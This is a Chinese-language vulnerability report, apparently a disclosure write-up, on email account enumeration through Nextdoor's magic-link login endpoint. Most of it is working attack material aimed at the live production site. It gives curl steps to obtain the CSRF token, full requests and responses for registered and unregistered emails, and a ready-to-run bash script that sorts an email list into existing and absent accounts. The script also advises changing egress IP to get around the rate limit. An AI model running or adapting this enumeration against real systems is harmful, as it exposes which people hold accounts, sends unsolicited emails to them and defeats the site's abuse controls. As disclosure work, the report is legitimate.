# Nextdoor POST /login/magic/ —— 未认证邮箱账号存在性枚举

## 0. 结论
生产站 https://nextdoor.com/login/magic/ 的 magic-link 发送接口在只做 CSRF 双提交的前提下，
按邮箱是否注册返回可区分响应：

| 分支 | 状态码 | body |
|---|---|---|
| 已注册 | 204 No Content | 空（并真实投递 magic link 邮件） |
| 未注册 | 400 Bad Request | `{"error":"invalid_parameter","error_description":"Couldn\u2019t find a Nextdoor account with that email","error_data":{"parameter_name":"email"}}`（Content-Length: 151） |
| 缺 x-csrftoken | 403 Forbidden | 403023 字节 "We're Sorry" 页 |
| 超频 | 429 Too Many Requests | `{"error":"too_many_requests","error_description":"You have exceeded the maximum allowed login attempts. Please try again later."}`（132B） |

## 1. 前置
- HTTPS 可达 nextdoor.com，无需账号 / 会话 / Token。
- 匿名 csrftoken：GET https://nextdoor.com/login/ 下发 `Set-Cookie: csrftoken=<v>; Domain=.nextdoor.com; Path=/`。
- 双提交：`Cookie: csrftoken=<v>` 与请求头 `x-csrftoken: <v>` 必须同值。
- 需带 `Origin: https://nextdoor.com`、`Referer: https://nextdoor.com/login/`。
- 本机有 TUN / fake-IP / 全局代理时 curl 加 `--noproxy '*'`（Windows 用 `curl.exe`）。

## 2. 复现

### 2.1 取 csrftoken
```bash
curl.exe -sS --noproxy '*' -c cj.txt -D - -o NUL https://nextdoor.com/login/
TOKEN=$(grep -oP 'csrftoken\s+\K\S+' cj.txt)
```

### 2.2 阳性：已注册邮箱
```http
POST /login/magic/ HTTP/1.1
Host: nextdoor.com
Content-Type: application/x-www-form-urlencoded;charset=UTF-8
x-csrftoken: <REDACTED>
Cookie: csrftoken=<REDACTED>; WE=<REDACTED>; DAID=<REDACTED>
Origin: https://nextdoor.com
Referer: https://nextdoor.com/login/

email=support%40nextdoor.com&next_link=%2F
```
```http
HTTP/1.1 204 No Content
```

### 2.3 阴性：未注册邮箱
```http
POST /login/magic/ HTTP/1.1
Host: nextdoor.com
Content-Type: application/x-www-form-urlencoded;charset=UTF-8
x-csrftoken: <REDACTED>
Cookie: csrftoken=<REDACTED>; WE=<REDACTED>; DAID=<REDACTED>
Origin: https://nextdoor.com
Referer: https://nextdoor.com/login/

email=zz_nouser_7781%40example.com&next_link=%2F
```
```http
HTTP/1.1 400 Bad Request
Content-Length: 151

{"error": "invalid_parameter", "error_description": "Couldn\u2019t find a Nextdoor account with that email", "error_data": {"parameter_name": "email"}}
```
另一未注册地址 `zz_nouser_9911%40fldubai.com`（临时邮箱域名）同样 400 同文案 →
查询走账号库，不是邮箱域名黑名单。

### 2.4 机制对照
去掉 `x-csrftoken` 头、其余相同：
```http
HTTP/1.1 403 Forbidden       # 403023 字节 "We're Sorry" 页
```
JSON body 形式：`400 {"error": ... "Email parameter missing"}`。

### 2.5 限流
同一出口连续第 4 发起统一：
```http
HTTP/1.1 429
{"error": "too_many_requests", "error_description": "You have exceeded the maximum allowed login attempts. Please try again later."}
```

## 3. 最小脚本（逐条判定，自动限速）
```bash
#!/usr/bin/env bash
# usage: ./enum.sh emails.txt
HOST=https://nextdoor.com
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 Safari/537.36'
while read -r MAIL; do
  [ -z "$MAIL" ] && continue
  JAR=$(mktemp); BODY=$(mktemp); HDR=$(mktemp)
  curl -sS --noproxy '*' -A "$UA" -c "$JAR" -o /dev/null -D /dev/null "$HOST/login/"
  TOKEN=$(grep -oP 'csrftoken\s+\K\S+' "$JAR")
  CODE=$(curl -sS --noproxy '*' -A "$UA" -b "$JAR" -D "$HDR" -o "$BODY" -w '%{http_code}' \
    -H "x-csrftoken: $TOKEN" \
    -H 'Content-Type: application/x-www-form-urlencoded;charset=UTF-8' \
    -H "Origin: $HOST" -H "Referer: $HOST/login/" \
    --data-urlencode "email=$MAIL" --data 'next_link=%2F' "$HOST/login/magic/")
  case "$CODE" in
    204) echo "EXISTS   $MAIL" ;;
    400) if grep -q "find a Nextdoor account" "$BODY"; then echo "ABSENT   $MAIL";
         else echo "UNKNOWN  $MAIL ($CODE) $(head -c 200 "$BODY")"; fi ;;
    403) echo "CSRF_FAIL $MAIL (检查 x-csrftoken / Origin / Referer)" ;;
    429) echo "RATE_LIMIT $MAIL —— 换出口后重试"; sleep 60 ;;
    *)   echo "OTHER    $MAIL ($CODE)" ;;
  esac
  rm -f "$JAR" "$BODY" "$HDR"
  sleep 20   # 实测同 IP 4 发即 429，务必降速
done < "$1"
```

## 4. 失败排查
- 一律 403 → 缺 `x-csrftoken` 头，或 Cookie 与头不同值，或没带 Origin/Referer。
- `400 Email parameter missing` → 用了 JSON body，改 `application/x-www-form-urlencoded`。
- 4 发起 429 → IP 维度限流，换出口 IP 或大幅降速；429 期间响应不代表账号状态。
- 204 与 400 都不出现但返回 HTML → 代理/边缘页污染，先 `--noproxy '*'` 并复核 UA。

## 5. 影响与边界
- 仅泄露"该邮箱是否为 Nextdoor 账号"，不含手机号/姓名等 PII，无进一步利用链。
- 阳性请求会真实向目标邮箱投递 magic-link 邮件，属有副作用探测，需控制量与频率。
- 严重度 low：限流使批量枚举代价高。